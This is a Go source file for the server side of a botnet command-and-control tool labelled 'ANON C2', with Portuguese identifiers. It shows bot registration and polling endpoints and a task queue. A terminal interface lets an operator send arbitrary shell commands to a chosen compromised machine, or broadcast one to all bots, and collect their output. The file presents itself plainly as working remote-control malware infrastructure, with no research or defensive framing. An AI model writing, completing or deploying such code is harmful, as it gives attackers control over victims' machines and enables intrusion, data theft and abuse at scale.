// servidor/principal.go
package main

import (
	"encoding/json"
	"flag"
	"fmt"
	"net/http"
	"os"
	"sort"
	"strings"
	"sync"
	"time"

	tea "github.com/charmbracelet/bubbletea"
	"github.com/charmbracelet/lipgloss"

	"botnet/interno"
)

type Bot struct {
	Reg        interno.Registro
	Primeiro   time.Time
	Visto      time.Time
	Pendentes  []interno.Tarefa
	Resultados []interno.Resultado
	Env        int
	Rec        int
}

type Estado struct {
	mu      sync.Mutex
	bots    map[string]*Bot
	eventos []string
	seq     int
	inicio  time.Time
}

func NovoEstado() *Estado {
	return &Estado{bots: make(map[string]*Bot), inicio: time.Now()}
}

func (e *Estado) anotar(f string, a ...any) {
	ts := time.Now().Format("15:04:05")
	e.eventos = append(e.eventos, "["+ts+"] "+fmt.Sprintf(f, a...))
	if len(e.eventos) > 2000 {
		e.eventos = e.eventos[len(e.eventos)-2000:]
	}
}

func (e *Estado) Registrar(r interno.Registro) {
	e.mu.Lock()
	defer e.mu.Unlock()
	b, ok := e.bots[r.ID]
	agora := time.Now()
	if !ok {
		b = &Bot{Primeiro: agora}
		e.bots[r.ID] = b
		e.anotar("+ %s entrou (%s/%s) %s", r.ID, r.SO, r.Arq, r.IP)
	} else {
		e.anotar("~ %s reconectou", r.ID)
	}
	b.Reg = r
	b.Visto = agora
}

func (e *Estado) Sinal(id string) *interno.Tarefa {
	e.mu.Lock()
	defer e.mu.Unlock()
	b, ok := e.bots[id]
	if !ok {
		return nil
	}
	b.Visto = time.Now()
	if len(b.Pendentes) == 0 {
		return nil
	}
	t := b.Pendentes[0]
	b.Pendentes = b.Pendentes[1:]
	return &t
}

func (e *Estado) Resultado(r interno.Resultado) {
	e.mu.Lock()
	defer e.mu.Unlock()
	b, ok := e.bots[r.BotID]
	if !ok {
		return
	}
	b.Visto = time.Now()
	b.Rec++
	b.Resultados = append(b.Resultados, r)
	if len(b.Resultados) > 200 {
		b.Resultados = b.Resultados[len(b.Resultados)-200:]
	}
	if r.Erro != "" {
		e.anotar("! %s [%s] %s", r.BotID, r.TarefaID, r.Erro)
	}
	out := strings.TrimRight(r.Saida, "\n")
	if out != "" {
		for i, ln := range strings.Split(out, "\n") {
			if i == 0 {
				e.anotar("<- %s [%s] %s", r.BotID, r.TarefaID, ln)
			} else {
				e.anotar("   %s", ln)
			}
		}
	}
}

func (e *Estado) Enfileirar(id, cmd string) (string, bool) {
	e.mu.Lock()
	defer e.mu.Unlock()
	b, ok := e.bots[id]
	if !ok {
		return "", false
	}
	e.seq++
	tid := fmt.Sprintf("t%d", e.seq)
	b.Pendentes = append(b.Pendentes, interno.Tarefa{ID: tid, Comando: cmd})
	b.Env++
	e.anotar("-> %s [%s] %s", id, tid, cmd)
	return tid, true
}

func (e *Estado) Transmitir(cmd string) int {
	e.mu.Lock()
	defer e.mu.Unlock()
	n := 0
	for _, b := range e.bots {
		e.seq++
		tid := fmt.Sprintf("t%d", e.seq)
		b.Pendentes = append(b.Pendentes, interno.Tarefa{ID: tid, Comando: cmd})
		b.Env++
		n++
	}
	e.anotar("=> broadcast %q -> %d bots", cmd, n)
	return n
}

func (e *Estado) Instantaneo() []*Bot {
	e.mu.Lock()
	defer e.mu.Unlock()
	out := make([]*Bot, 0, len(e.bots))
	for _, b := range e.bots {
		out = append(out, b)
	}
	sort.Slice(out, func(i, j int) bool { return out[i].Reg.ID < out[j].Reg.ID })
	return out
}

func (e *Estado) Eventos() []string {
	e.mu.Lock()
	defer e.mu.Unlock()
	out := make([]string, len(e.eventos))
	copy(out, e.eventos)
	return out
}

func (e *Estado) Limpar() {
	e.mu.Lock()
	e.eventos = nil
	e.mu.Unlock()
}

func ipCliente(r *http.Request) string {
	if x := r.Header.Get("X-Forwarded-For"); x != "" {
		return strings.TrimSpace(strings.Split(x, ",")[0])
	}
	h, _, err := strings.Cut(r.RemoteAddr, ":")
	if err {
		return h
	}
	return r.RemoteAddr
}

func iniciarHTTP(e *Estado, addr string) {
	mux := http.NewServeMux()

	mux.HandleFunc("/registrar", func(w http.ResponseWriter, r *http.Request) {
		var reg interno.Registro
		if err := json.NewDecoder(r.Body).Decode(&reg); err != nil {
			http.Error(w, "json ruim", 400)
			return
		}
		if reg.ID == "" {
			http.Error(w, "sem id", 400)
			return
		}
		if reg.IP == "" {
			reg.IP = ipCliente(r)
		}
		e.Registrar(reg)
		w.WriteHeader(200)
	})

	mux.HandleFunc("/sinal", func(w http.ResponseWriter, r *http.Request) {
		id := r.URL.Query().Get("id")
		if id == "" {
			http.Error(w, "sem id", 400)
			return
		}
		t := e.Sinal(id)
		if t == nil {
			w.WriteHeader(204)
			return
		}
		json.NewEncoder(w).Encode(t)
	})

	mux.HandleFunc("/resultado", func(w http.ResponseWriter, r *http.Request) {
		var res interno.Resultado
		if err := json.NewDecoder(r.Body).Decode(&res); err != nil {
			http.Error(w, "json ruim", 400)
			return
		}
		e.Resultado(res)
		w.WriteHeader(200)
	})

	go func() {
		if err := http.ListenAndServe(addr, mux); err != nil {
			fmt.Fprintln(os.Stderr, "http:", err)
		}
	}()
}

type tickMsg time.Time

type modelo struct {
	estado    *Estado
	endereco  string
	bots      []*Bot
	cursor    int
	entrada   string
	historico []string
	histIdx   int
	largura   int
	altura    int
}

func novoModelo(e *Estado, end string) modelo {
	return modelo{estado: e, endereco: end, histIdx: -1}
}

func (m modelo) Init() tea.Cmd {
	return tea.Tick(time.Second, func(t time.Time) tea.Msg { return tickMsg(t) })
}

func (m modelo) Update(msg tea.Msg) (tea.Model, tea.Cmd) {
	switch msg := msg.(type) {
	case tickMsg:
		m.bots = m.estado.Instantaneo()
		m.limitarCursor()
		return m, tea.Tick(time.Second, func(t time.Time) tea.Msg { return tickMsg(t) })

	case tea.WindowSizeMsg:
		m.largura = msg.Width
		m.altura = msg.Height
		return m, nil

	case tea.KeyMsg:
		m.bots = m.estado.Instantaneo()
		m.limitarCursor()
		return m.tecla(msg)
	}
	return m, nil
}

func (m *modelo) limitarCursor() {
	if m.cursor >= len(m.bots) {
		m.cursor = len(m.bots) - 1
	}
	if m.cursor < 0 {
		m.cursor = 0
	}
}

func (m modelo) tecla(msg tea.KeyMsg) (tea.Model, tea.Cmd) {
	switch msg.Type {
	case tea.KeyCtrlC:
		return m, tea.Quit
	case tea.KeyUp:
		if len(m.bots) > 0 && m.entrada == "" {
			if m.cursor > 0 {
				m.cursor--
			}
		} else {
			m.historicoCima()
		}
		return m, nil
	case tea.KeyDown:
		if m.entrada == "" {
			if m.cursor < len(m.bots)-1 {
				m.cursor++
			}
		} else {
			m.historicoBaixo()
		}
		return m, nil
	case tea.KeyRunes:
		m.entrada += string(msg.Runes)
		return m, nil
	case tea.KeyBackspace:
		r := []rune(m.entrada)
		if len(r) > 0 {
			m.entrada = string(r[:len(r)-1])
		}
		return m, nil
	case tea.KeyEnter:
		linha := strings.TrimSpace(m.entrada)
		m.entrada = ""
		m.histIdx = -1
		if linha == "" {
			return m, nil
		}
		m.historico = append(m.historico, linha)
		m.executar(linha)
		return m, nil
	}
	return m, nil
}

func (m *modelo) historicoCima() {
	n := len(m.historico)
	if n == 0 {
		return
	}
	if m.histIdx == -1 {
		m.histIdx = n - 1
	} else if m.histIdx > 0 {
		m.histIdx--
	}
	m.entrada = m.historico[m.histIdx]
}

func (m *modelo) historicoBaixo() {
	n := len(m.historico)
	if m.histIdx == -1 {
		return
	}
	if m.histIdx < n-1 {
		m.histIdx++
		m.entrada = m.historico[m.histIdx]
	} else {
		m.histIdx = -1
		m.entrada = ""
	}
}

func (m *modelo) executar(linha string) {
	if strings.HasPrefix(linha, "/") {
		m.comando(linha)
		return
	}
	if len(m.bots) == 0 {
		m.estado.anotar("! nenhum bot conectado")
		return
	}
	m.limitarCursor()
	id := m.bots[m.cursor].Reg.ID
	if _, ok := m.estado.Enfileirar(id, linha); !ok {
		m.estado.anotar("! %s sumiu", id)
	}
}

func (m *modelo) comando(linha string) {
	partes := strings.SplitN(linha, " ", 2)
	switch partes[0] {
	case "/help", "/h":
		m.estado.anotar("help: <cmd> manda pro bot · /bcast <cmd> · /clear · /quit")
	case "/clear", "/c":
		m.estado.Limpar()
	case "/bcast", "/b":
		if len(partes) < 2 || partes[1] == "" {
			m.estado.anotar("! uso: /bcast <cmd>")
			return
		}
		m.estado.Transmitir(partes[1])
	case "/quit", "/q":
		os.Exit(0)
	default:
		m.estado.anotar("! comando desconhecido: %s", partes[0])
	}
}

func (m modelo) View() string {
	if m.largura == 0 {
		return ""
	}

	agora := time.Now()
	online := 0
	pend := 0
	for _, b := range m.bots {
		if agora.Sub(b.Visto) < 30*time.Second {
			online++
		}
		pend += len(b.Pendentes)
	}

	muted := lipgloss.NewStyle().Foreground(lipgloss.Color("240"))
	titulo := lipgloss.NewStyle().Bold(true).Foreground(lipgloss.Color("63")).Render("ANON C2")
	sep := titulo + muted.Render(fmt.Sprintf(" · %s · %d bots · %d online · %d fila · %s",
		m.endereco, len(m.bots), online, pend, durCurta(agora.Sub(m.estado.inicio))))

	linha := muted.Render(strings.Repeat("─", m.largura))

	larguraEsq := 32
	if larguraEsq > m.largura/2 {
		larguraEsq = m.largura / 2
	}
	larguraDir := m.largura - larguraEsq - 3
	if larguraDir < 10 {
		larguraDir = 10
	}
	alturaCorpo := m.altura - 5
	if alturaCorpo < 3 {
		alturaCorpo = 3
	}

	esq := m.verBots(larguraEsq, alturaCorpo, agora)
	dir := m.verEventos(larguraDir, alturaCorpo)
	corpo := lipgloss.JoinHorizontal(lipgloss.Top, esq, " │ ", dir)

	prompt := muted.Render("> ")
	if len(m.bots) > 0 {
		id := m.bots[m.cursor].Reg.ID
		if len(id) > 14 {
			id = id[:14] + "…"
		}
		prompt = lipgloss.NewStyle().Bold(true).Foreground(lipgloss.Color("205")).Render(id+" › ")
	}
	entrada := prompt + m.entrada +
		lipgloss.NewStyle().Foreground(lipgloss.Color("240")).Render("▊")

	return sep + "\n" + linha + "\n" + corpo + "\n" + linha + "\n" + entrada
}

func (m modelo) verBots(w, h int, agora time.Time) string {
	muted := lipgloss.NewStyle().Foreground(lipgloss.Color("240"))
	sel := lipgloss.NewStyle().Bold(true).Foreground(lipgloss.Color("205"))
	verde := lipgloss.NewStyle().Foreground(lipgloss.Color("82"))
	marrom := lipgloss.NewStyle().Foreground(lipgloss.Color("240"))
	amarelo := lipgloss.NewStyle().Foreground(lipgloss.Color("214"))

	var out []string
	out = append(out, muted.Render("BOTS"))

	if len(m.bots) == 0 {
		out = append(out, muted.Render("  (vazio)"))
		return strings.Join(out, "\n")
	}

	largNome := w - 14
	if largNome < 6 {
		largNome = 6
	}
	for i, b := range m.bots {
		if i >= h-1 {
			break
		}
		marca := "  "
		nome := encurtar(b.Reg.ID, largNome)
		if i == m.cursor {
			marca = sel.Render("› ")
			nome = sel.Render(nome)
		}
		ponto := marrom.Render("○")
		if agora.Sub(b.Visto) < 30*time.Second {
			ponto = verde.Render("●")
		}
		fila := ""
		if len(b.Pendentes) > 0 {
			fila = amarelo.Render(fmt.Sprintf(" %d", len(b.Pendentes)))
		}
		out = append(out, fmt.Sprintf("%s%s %s%s", marca, nome, ponto, fila))
	}
	return strings.Join(out, "\n")
}

func (m modelo) verEventos(w, h int) string {
	muted := lipgloss.NewStyle().Foreground(lipgloss.Color("240"))
	ev := m.estado.Eventos()
	var out []string
	out = append(out, muted.Render("EVENTOS"))
	ini := len(ev) - (h - 1)
	if ini < 0 {
		ini = 0
	}
	for _, e := range ev[ini:] {
		out = append(out, encurtar(e, w))
	}
	return strings.Join(out, "\n")
}

func encurtar(s string, w int) string {
	if w <= 0 {
		return ""
	}
	r := []rune(s)
	if len(r) <= w {
		return s
	}
	if w == 1 {
		return string(r[:1])
	}
	return string(r[:w-1]) + "…"
}

func durCurta(d time.Duration) string {
	d = d.Truncate(time.Second)
	h := int(d.Hours())
	m := int(d.Minutes()) % 60
	s := int(d.Seconds()) % 60
	if h > 0 {
		return fmt.Sprintf("%dh%02dm", h, m)
	}
	if m > 0 {
		return fmt.Sprintf("%dm%02ds", m, s)
	}
	return fmt.Sprintf("%ds", s)
}

func main() {
	end := flag.String("endereco", ":8080", "endereço de escuta")
	flag.Parse()

	st := NovoEstado()
	iniciarHTTP(st, *end)

	p := tea.NewProgram(novoModelo(st, *end), tea.WithAltScreen())
	if _, err := p.Run(); err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
}